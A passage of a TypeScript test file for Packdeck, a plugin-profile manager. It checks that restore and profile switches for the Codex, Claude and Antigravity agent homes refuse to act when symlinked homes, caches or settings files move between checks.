  const { homes, engine } = withRunner(t, () => {});
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const elsewhere = path.join(path.dirname(homes.packdeck), "elsewhere-plugins");
  fs.renameSync(plugins, elsewhere);
  fs.mkdirSync(path.join(elsewhere, "pd-work"), { recursive: true });
  fs.symlinkSync(elsewhere, plugins, "junction");
  fs.rmSync(path.join(elsewhere, "pd-work"), { recursive: true, force: true });
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not finish rewriting")), lines.join(String.fromCharCode(10)));
});

// A generated plugin path that is a dangling link is not a plugin that was never written: restore names it as not rewritten.
test("restore names a generated plugin whose path is a link to nothing instead of calling it absent", (t) => {
  const { homes, engine } = withRunner(t, () => {});
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.rmSync(plugin, { recursive: true, force: true });
  fs.symlinkSync(path.join(path.dirname(homes.packdeck), "nowhere"), plugin, "junction");
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not finish rewriting")), lines.join(String.fromCharCode(10)));
});

// The skip stays in what restore says when a later plugin's rewrite fails.
test("restore still names a skipped generated plugin when a later plugin's rewrite fails", (t) => {
  const { homes, engine, pack } = withRunner(t, () => {});
  engine.createProfile("Play");
  engine.addToProfile("Play", pack.id);
  engine.on("Play");
  const part = (engine.parts() as Array<{ id: string; hash: string; label: string }>).find((item) => item.label === "tool server notes")!;
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const behind = path.join(path.dirname(homes.packdeck), "behind-plugin");
  fs.renameSync(path.join(plugins, "pd-work"), behind);
  fs.symlinkSync(behind, path.join(plugins, "pd-work"), "junction");
  const before = pluginTree(behind);
  const unlink = fs.unlinkSync;
  t.mock.method(fs, "unlinkSync", (file: fs.PathLike) => {
    if (path.resolve(String(file)) === path.join(plugins, "pd-play", "codex-mcp.json")) throw new Error("disk full");
    return unlink(file);
  });
  assert.throws(() => engine.restore(), (error: Error) => /disk full/.test(error.message) && /pd-work/.test(error.message) && /did not finish rewriting/.test(error.message));
  assert.deepEqual(pluginTree(behind), before);
});

// Codex's own install runs, as a real process, with CODEX_HOME set to the place Packdeck wrote Codex's settings, even
// when the Codex home's spelling leads elsewhere by the time the install starts.
test("codex plugin add runs in the Codex home whose settings were written, though the home's link moves after", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "codex-first"), path.join(root, "codex-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  fs.mkdirSync(path.dirname(homes.codex), { recursive: true });
  fs.symlinkSync(first, homes.codex, "junction");
  fs.mkdirSync(homes.gemini, { recursive: true });
  // Only Codex needs a child process. A claude.cmd would not contain Claude lookup on Windows:
  // the launcher takes .cmd only for Codex and would keep looking for a Claude executable.
  const tools = path.join(root, "tools");
  fs.mkdirSync(tools);
  const marker = path.join(root, "codex-home.txt");
  if (process.platform === "win32") {
    fs.writeFileSync(path.join(tools, "codex.cmd"), `@echo %CODEX_HOME%>"${marker}"\r\n`);
  } else {
    fs.writeFileSync(path.join(tools, "codex"), '#!/bin/sh\nprintf %s "$CODEX_HOME" > "$HOME/codex-home.txt"\n', { mode: 0o755 });
  }
  const env: NodeJS.ProcessEnv = Object.fromEntries(Object.entries(process.env).filter(([key]) => key.toUpperCase() !== "PATH" && !key.toUpperCase().startsWith("PACKDECK_")));
  Object.assign(env, { HOME: root, USERPROFILE: root, PATH: standInPath(tools), NoDefaultCurrentDirectoryInExePath: "1", CODEX_HOME: homes.codex });
  const codex = commandRunner(env, homes);
  let moved = false;
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: true,
    runner: {
      run: (agent, args, home) => agent === "codex" ? codex.run(agent, args, home) : success,
    },
    beforeWrite: (file) => {
      // Codex's settings are written by now; its home's link is pointed at another folder before codex runs.
      if (moved || path.basename(file) !== "config.json") return;
      moved = true;
      fs.unlinkSync(homes.codex);
      fs.symlinkSync(second, homes.codex, "junction");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  assert.ok(moved);
  assert.ok(fs.existsSync(path.join(first, "config.toml")));
  assert.equal(fs.readFileSync(marker, "utf8").trim(), fs.realpathSync.native(first));
  assert.ok(effects.includes(`Codex: reported installing pd-work@packdeck, but Packdeck found no copy of it in the Codex home ${fs.realpathSync.native(first)}, so Packdeck does not manage it and packdeck restore will not uninstall it`), effects.join("\n"));
});

// Antigravity's copy is recorded as Packdeck's only at the place the switch checked: an Antigravity home pointed at
// another folder during the install leaves the copy found there unclaimed, with a notice.
test.skip("an Antigravity install is not recorded for a home that leads elsewhere by the time it finishes", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(first, homes.gemini, "junction");
  const other = path.join(second, "plugins", "pd-work");
  fs.mkdirSync(other, { recursive: true });
  fs.writeFileSync(path.join(other, "mine.txt"), "put here by hand");
  const runner: CommandRunner = {
    run: (agent, args) => {
      agyInstall(homes, agent, args);
      if (agent === "agy" && args[1] === "install") {
        fs.unlinkSync(homes.gemini);
        fs.symlinkSync(second, homes.gemini, "junction");
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  const recorded = Object.keys(JSON.parse(fs.readFileSync(path.join(homes.packdeck, "state.json"), "utf8")).antigravityCopies ?? {});
  assert.deepEqual(recorded.filter((key) => key.startsWith(fs.realpathSync.native(second))), []);
  assert.ok(effects.includes(`Antigravity's copy at ${path.join(fs.realpathSync.native(first), "plugins", "pd-work")} could not be checked after its install, since the Antigravity home now leads elsewhere, so Packdeck does not count it as its own; it may still run hooks or tool servers`), effects.join("\n"));
});

// Dormant containment sends no agy command even if the configured home changes during a profile switch.
test("agy is sent nothing once the Antigravity home leads to another folder than the one checked", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(first, homes.gemini, "junction");
  const sent: string[][] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy") sent.push(args);
      // Move the Antigravity home while another agent's command is running.
      if (agent === "claude" && args[1] === "install") {
        fs.unlinkSync(homes.gemini);
        fs.symlinkSync(second, homes.gemini, "junction");
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(sent, []);
  assert.ok(!fs.existsSync(path.join(first, "plugins", "pd-work")));
  assert.ok(!fs.existsSync(path.join(second, "plugins", "pd-work")));
});

// Codex's settings are written only where no copy of a profile's plugin is one this library cannot verify it
// installed, checked at the very place they are about to be written, though the Codex home led elsewhere as the switch began.
test("codex settings are not written beside a copy Packdeck did not install, though the home moved there during the switch", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "codex-first"), path.join(root, "codex-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  // A copy installed by hand in the second home, in the version folder Codex's cache uses.
  fs.mkdirSync(path.join(second, "plugins", "cache", "packdeck", "pd-work", "0.1.0"), { recursive: true });
  fs.mkdirSync(path.dirname(homes.codex), { recursive: true });
  fs.symlinkSync(first, homes.codex, "junction");
  fs.mkdirSync(homes.claude, { recursive: true });
  const sent: string[][] = [];
  let moved = false;
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: true,
    runner: { run: (agent, args) => (agent === "codex" && sent.push(args), success) },
    beforeWrite: (file) => {
      // Claude's settings are written before Codex's; the Codex home is pointed at the second folder then.
      if (moved || path.basename(file) !== "settings.json") return;
      moved = true;
      fs.unlinkSync(homes.codex);
      fs.symlinkSync(second, homes.codex, "junction");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  assert.throws(() => engine.on("Work"), /Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy/);
  assert.ok(moved);
  assert.ok(!fs.existsSync(path.join(second, "config.toml")));
  assert.deepEqual(sent, []);
});

// Codex's cached copy counts as Packdeck's only on a route from the Codex home with no link: a cache folder moved and
// linked back holds the very folder Packdeck's install left, yet restore does not ask Codex to remove it.
test("restore does not remove a Codex copy whose cache folder is reached through a link", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  assert.ok(fs.readdirSync(path.join(cache, "pd-work")).length > 0);
  const moved = path.join(homes.codex, "plugins", "cache-moved");
  fs.renameSync(cache, moved);
  fs.symlinkSync(moved, cache, "junction");
  sent.length = 0;
  engine.restore();
  assert.deepEqual(sent.filter((args) => args[1] === "remove"), []);
  assert.match(fs.readFileSync(path.join(homes.codex, "config.toml"), "utf8"), /\[plugins\."pd-work@packdeck"\]/);
});

// Dormant containment sends no agy command for a taken-over plugin even if its configured home moves.
test("agy does not switch a taken-over native plugin once the Antigravity home leads elsewhere", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const source = path.join(root, "source", "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const manifest = path.join(source, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "toolbelt" }));
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) {
    fs.mkdirSync(path.join(folder, "plugins", "toolbelt"), { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), JSON.stringify({ plugins: { toolbelt: { enabled: false } } }));
  }
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(first, homes.gemini, "junction");
  const sent: string[][] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy") sent.push(args);
      // Move the Antigravity home while another agent's command is running.
      if (agent === "claude" && args[1] === "install") {
        fs.unlinkSync(homes.gemini);
        fs.symlinkSync(second, homes.gemini, "junction");
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(first, "config.json"), "utf8")).plugins.toolbelt, { enabled: true });
  assert.deepEqual(sent, []);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(second, "config.json"), "utf8")).plugins.toolbelt, { enabled: false });
});

// A version folder of Codex's cache that is a link is a copy Packdeck cannot check: never absent, so a switch with
// agent commands on changes nothing while it stays, as for any copy Packdeck cannot verify it installed.
test("a linked version folder in Codex's cache counts as a copy Packdeck cannot verify", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const [version] = fs.readdirSync(cache);
  const moved = path.join(homes.codex, "version-moved");
  fs.renameSync(path.join(cache, version), moved);
  fs.symlinkSync(moved, path.join(cache, version), "junction");
  sent.length = 0;
  assert.throws(() => engine.off("Work"), /Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy/);
  assert.deepEqual(sent, []);
});

// Restore leaves a Codex copy it cannot check, with its install on record and the settings kept for it, and a later
// restore removes it once the cache is reached plainly again.
test("a restore that left a Codex copy it could not check removes it once the cache is plain again", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const config = path.join(homes.codex, "config.toml");
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  const moved = path.join(homes.codex, "plugins", "cache-moved");
  fs.renameSync(cache, moved);
  fs.symlinkSync(moved, cache, "junction");
  sent.length = 0;
  const notices = engine.restore();
  assert.deepEqual(sent, []);
  assert.ok(notices.some((line) => line.startsWith("Codex's copy of pd-work@packdeck could not be checked")), notices.join("\n"));
  assert.match(fs.readFileSync(config, "utf8"), /\[plugins\."pd-work@packdeck"\]/);
  fs.unlinkSync(cache);
  fs.renameSync(moved, cache);
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
  assert.doesNotMatch(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /pd-work@packdeck|marketplaces\.packdeck/);
});

// Codex's profile folder in its cache being something Packdeck cannot list, such as a file in its place, is not an
// absent copy: a switch with agent commands on changes nothing while it stays, as for any copy it cannot verify.
test("a file in place of Codex's profile cache folder counts as a copy Packdeck cannot verify", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  fs.rmSync(cache, { recursive: true });
  fs.writeFileSync(cache, "not a folder");
  sent.length = 0;
  assert.throws(() => engine.off("Work"), /Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy/);
  assert.deepEqual(sent, []);
});

// Restore gives up a Codex install on record before sending its removal, then checks the settings once more: an edit
// made meanwhile sends nothing, keeps the edit and keeps the install, so a later restore removes it.
test("restore sends no Codex removal when the settings change after the install is given up, and finishes later", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const config = path.join(homes.codex, "config.toml");
  const stateFile = path.join(homes.packdeck, "state.json");
  const rename = fs.renameSync;
  let armed = true;
  // The edit lands as the state that gives up the install is saved, between restore's checks and its removal.
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (!armed || path.resolve(String(to)) !== path.resolve(stateFile)) return;
    const files = Object.values(JSON.parse(fs.readFileSync(stateFile, "utf8")).files ?? {}) as Array<{ codexInstalls?: string[] }>;
    if (files.some((book) => book.codexInstalls?.includes("pd-work@packdeck"))) return;
    armed = false;
    fs.writeFileSync(config, `# mine\n${fs.readFileSync(config, "utf8")}`);
  });
  sent.length = 0;
  assert.throws(() => engine.restore(), /config\.toml changed while Packdeck was reading it; Codex's copy of pd-work@packdeck was not removed/);
  assert.deepEqual(sent, []);
  assert.equal(armed, false);
  assert.match(fs.readFileSync(config, "utf8"), /# mine/);
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
  assert.match(fs.readFileSync(config, "utf8"), /# mine/);
});

// A state publication can put the restore caller beyond the default ten error frames.
// Inspect function names without changing the process-wide stack limit.
const calledFrom = (name: string) => getCallSites(40, { sourceMap: false }).some((frame) => frame.functionName === name);

// Points the Codex home at another folder holding the same settings bytes; returns how to put it back.
function moveCodexHome(homes: ReturnType<typeof defaultHomes>): () => void {
  const other = path.join(path.dirname(homes.codex), "codex-other");
  const moved = path.join(path.dirname(homes.codex), "codex-moved");
  fs.mkdirSync(other);
  fs.copyFileSync(path.join(homes.codex, "config.toml"), path.join(other, "config.toml"));
  fs.renameSync(homes.codex, moved);
  fs.symlinkSync(other, homes.codex, "junction");
  return () => {
    fs.unlinkSync(homes.codex);
    fs.renameSync(moved, homes.codex);
    fs.rmSync(other, { recursive: true });
  };
}

// The settings file's place is checked last before add, after the settings read and the look at the cache: a settings
// route replaced right after that look, even by a file with the same bytes, gets no install.
test("codex plugin add is not sent once Codex's settings file is reached elsewhere after its last look", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  engine.off("Work");
  const lstat = fs.lstatSync;
  const read = fs.readFileSync;
  let reads = 0;
  let swapped = false;
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    if (calledFrom("readCodexSettings") && calledFrom("registerCodex")) reads++;
    return read(target, options as never);
  });
  // The route is replaced at the look at the copy that follows the last reading of the settings.
  t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
    const stats = lstat(target, options);
    if (!swapped && reads === 2 && path.basename(path.dirname(String(target))) === "pd-work" && calledFrom("registerCodex")) {
      swapped = true;
      moveCodexHome(homes);
    }
    return stats;
  });
  sent.length = 0;
  const { effects } = engine.on("Work");
  assert.equal(swapped, true);
  assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
  assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Codex's settings file is no longer at")), effects.join("\n"));
});

// Restore checks the settings file's place last before remove, after its last read of the settings and its last look
// at the copy: a settings route replaced then, even by a file with the same bytes, gets no removal, and the install
// stays for a later restore.
test("restore sends no Codex removal once the settings file is reached elsewhere after its last look", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const lstat = fs.lstatSync;
  let looks = 0;
  let putBack: (() => void) | null = null;
  // Restore looks at the version folder once to decide, then once more after its last settings read, just before the
  // removal; the swap lands after that second look.
  const mocked = t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
    const stats = lstat(target, options);
    if (!putBack && path.basename(path.dirname(String(target))) === "pd-work" && calledFrom("restoreCodex") && ++looks === 2) putBack = moveCodexHome(homes);
    return stats;
  });
  sent.length = 0;
  assert.throws(() => engine.restore(), /config\.toml is no longer at/);
  assert.ok(putBack, "the settings route was replaced");
  assert.deepEqual(sent, []);
  mocked.mock.restore();
  putBack!();
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
});

// An install restore puts off because its copy could not be read keeps its Codex settings by that decision, even when
// the cache reads differently by the time the settings are put back.
test("restore keeps the settings of a Codex install it put off, though the cache then reads as empty", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const config = path.join(homes.codex, "config.toml");
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const readdir = fs.readdirSync;
  const lstat = fs.lstatSync;
  // Restore's own look at the cache cannot list it; the settings step then finds the folder missing.
  const listing = t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
    if (path.resolve(String(target)) === path.resolve(cache) && calledFrom("restoreCodex")) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    return readdir(target, options as never);
  });
  const looking = t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
    if (path.resolve(String(target)) === path.resolve(cache) && calledFrom("keptCodexTables")) throw Object.assign(new Error("ENOENT: no such file or directory"), { code: "ENOENT" });
    return lstat(target, options);
  });
  sent.length = 0;
  const notices = engine.restore();
  assert.ok(notices.includes(`Packdeck could not check ${cache}, since it cannot open it; the affected Codex plugin settings were left as they are, and it may still hold hooks or tool servers`), notices.join("\n"));
  assert.deepEqual(sent, []);
  assert.match(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /\[plugins\."pd-work@packdeck"\]/);
  listing.mock.restore();
  looking.mock.restore();
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
  assert.doesNotMatch(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /pd-work@packdeck/);
});

// Codex installs from the marketplace its settings name, so add is sent only while Packdeck's marketplace table is as
// the switch wrote it; an edit elsewhere in the settings at the same moment still lets add go.
test("codex plugin add is sent past an unrelated settings edit but not once Packdeck's marketplace source changed", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  engine.off("Work");
  const config = path.join(homes.codex, "config.toml");
  const read = fs.readFileSync;
  let edit: ((text: string) => string) | null = null;
  // The edit lands just before add reads the settings, after the switch wrote them.
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    if (edit && calledFrom("readCodexSettings") && calledFrom("registerCodex")) {
      const change = edit;
      edit = null;
      fs.writeFileSync(config, change(read(config, "utf8")));
    }
    return read(target, options as never);
  });
  edit = (text) => `# mine\n${text}`;
  sent.length = 0;
  engine.on("Work");
  assert.equal(edit, null);
  assert.deepEqual(sent.filter((args) => args[1] === "add"), [["plugin", "add", "pd-work@packdeck"]]);
  engine.off("Work");
  edit = (text) => text.replace(/^source = .*$/m, 'source = "C:/elsewhere/marketplace"');
  sent.length = 0;
  const { effects } = engine.on("Work");
  assert.equal(edit, null);
  assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
  assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in")), effects.join("\n"));
});

// The order restore keeps before it sends a Codex removal, as a written spec over the events one restore records: a
// look at the copy, a reading of the settings, a look at the version of the file the settings place holds, a check of
// the settings file's route, each publication of Packdeck's
// record (retired once it no longer lists the install) and the removal sent. Each of the copy, the settings and the
// route may change once, just before any event. A change landing at or before the retired publication must be seen by
// an observation of the same thing after it and before the removal is sent; a change after that thing's last
// observation, and any change while Codex carries out the removal, is outside what Packdeck can see, and the spec
// names those windows by the events they span.
type Watched = "copy" | "settings" | "route";
const watches: Record<string, Watched> = { look: "copy", read: "settings", version: "settings", route: "route" };
function removalOrder(events: string[]): { missed: string[]; unchecked: Record<Watched, string[]> } {
  const retired = events.indexOf("published:retired");
  const send = events.indexOf("send");
  const missed: string[] = [];
  const unchecked: Record<Watched, string[]> = { copy: [], settings: [], route: [] };
  if (retired < 0 || send < retired) missed.push("the removal is sent before the record gives the install up");
  for (const watched of ["copy", "settings"] as const) {
    if (!events.slice(0, Math.max(retired, 0)).some((event) => watches[event] === watched)) missed.push(`the ${watched} decides nothing before the record gives the install up`);
  }
  for (const watched of ["copy", "settings", "route"] as const) {
    for (let at = 0; at <= send; at++) {
      if (events.slice(at, send).some((event) => watches[event] === watched)) continue;
      if (at <= retired) missed.push(`a ${watched} change before ${events[at]} (event ${at}) is not seen`);
      else unchecked[watched].push(events[at]);
    }
  }
  return { missed, unchecked };
}

test("restore's Codex removal order: every change up to the retired publication is seen before the removal is sent", (t) => {
  // change names what is changed at the at-th point: the copy put back as another folder holding the same files, the
  // settings edited in place with a setting of the person's own in the plugin's table, or the settings put back as
  // another file holding the same bytes.
  const run = (change: "copy" | "settings" | "file", at: number) => {
    const events: string[] = [];
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") {
        events.push("send");
        fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
      }
    });
    const config = path.join(homes.codex, "config.toml");
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const [version] = fs.readdirSync(cache);
    const { lstatSync, readdirSync, readFileSync, renameSync, writeFileSync } = fs;
    const realpath = fs.realpathSync.native;
    let points = 0;
    let busy = false;
    let changedAt: string | null = null;
    // Repeats of one event in a row are one point, so a change lands once before each distinct step.
    const point = (event: string) => {
      if (busy || sent.length > 0 || !calledFrom("restoreCodex") || events.at(-1) === event) return;
      events.push(event);
      if (points++ !== at) return;
      busy = true;
      changedAt = event;
      if (change === "copy") {
        const aside = path.join(homes.codex, "version-aside");
        renameSync(path.join(cache, version), aside);
        fs.cpSync(aside, path.join(cache, version), { recursive: true });
        fs.rmSync(aside, { recursive: true });
      } else if (change === "settings") {
        writeFileSync(config, readFileSync(config, "utf8").replace('[plugins."pd-work@packdeck"]\n', '[plugins."pd-work@packdeck"]\nnote = "mine"\n'));
      } else {
        const text = readFileSync(config, "utf8");
        renameSync(config, `${config}.aside`);
        writeFileSync(config, text);
        fs.rmSync(`${config}.aside`);
      }
      busy = false;
    };
    const inCache = (target: fs.PathLike) => path.resolve(String(target)).toLowerCase().startsWith(path.resolve(cache).toLowerCase());
    t.mock.method(fs, "lstatSync", (target: fs.PathLike, options?: fs.StatSyncOptions) => {
      if (inCache(target)) point("look");
      else if (calledFrom("codexSettingsVersion") && !calledFrom("readCodexSettings")) point("version");
      return lstatSync(target, options);
    });
    t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
      if (inCache(target)) point("look");
      return readdirSync(target, options as never);
    });
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings")) point("read");
      return readFileSync(target, options as never);
    });
    t.mock.method(fs.realpathSync, "native", (target: fs.PathLike, options?: unknown) => {
      if (calledFrom("placeIf")) point("route");
      return realpath(target, options as never);
    });
    // A save of Packdeck's record is observed once published, by the record itself: whether it still lists the install.
    t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      renameSync(from, to);
      if (path.basename(String(to)) === "state.json") {
        const files = (JSON.parse(readFileSync(to, "utf8")) as { files: Record<string, { codexInstalls?: string[] }> }).files;
        point(Object.values(files).some((book) => book.codexInstalls?.includes("pd-work@packdeck")) ? "published" : "published:retired");
      }
    });
    sent.length = 0;
    let error: unknown = null;
    try {
      engine.restore();
    } catch (caught) {
      error = caught;
    }
    t.mock.restoreAll();
    return { events, sent, error, changedAt, kept: fs.existsSync(path.join(cache, version)), settings: fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "" };
  };
  const clean = run("copy", -1);
  assert.deepEqual(clean.sent, [["plugin", "remove", "pd-work@packdeck"]]);
  const order = removalOrder(clean.events);
  t.diagnostic(`order: ${clean.events.join(" ")}; unchecked copy: ${order.unchecked.copy.join(" ")}; settings: ${order.unchecked.settings.join(" ")}`);
  assert.deepEqual(order.missed, [], clean.events.join(" "));
  // The late windows: the copy is last looked at after the last reading of the settings, so only the look at the
  // settings file's version and route follows it; that version is looked at after every other step but the route
  // check; and the route is checked last of all.
  assert.ok(order.unchecked.copy.length > 0 && order.unchecked.copy.every((event) => event === "version" || event === "route" || event === "send"), order.unchecked.copy.join(" "));
  assert.ok(order.unchecked.settings.every((event) => event === "route" || event === "send"), order.unchecked.settings.join(" "));
  assert.deepEqual(order.unchecked.route, ["send"]);
  // The spec itself fails an order that looks at the copy again only before the record is published.
  const early = [...clean.events];
  const lastLook = early.lastIndexOf("look");
  early.splice(lastLook, 1);
  early.splice(early.indexOf("published:retired"), 0, "look");
  assert.ok(removalOrder(early).missed.some((line) => line.startsWith("a copy change")), early.join(" "));
  // The same order replayed on the real restore: a change before each point up to the last observation of what changed
  // sends nothing and keeps the copy, and the settings keep the person's own edit. The same bytes put back as another
  // file change nothing Codex reads until the last reading; after it they are another file, so nothing is sent.
  const lastRead = clean.events.lastIndexOf("read");
  for (const change of ["copy", "settings", "file"] as const) {
    const last = change === "copy" ? clean.events.lastIndexOf("look") : clean.events.lastIndexOf("version");
    for (let at = change === "file" ? lastRead + 1 : 0; at <= last; at++) {
      const replayed = run(change, at);
      assert.equal(replayed.changedAt, clean.events[at], `${change} changed before ${clean.events[at]} (event ${at}); events ${replayed.events.join(" ")}`);
      assert.deepEqual(replayed.sent, [], `${change} changed before ${clean.events[at]} (event ${at})`);
      assert.equal(replayed.kept, true, `${change} changed before ${clean.events[at]} (event ${at})`);
      if (change === "settings") assert.match(replayed.settings, /note = "mine"/);
    }
  }
});

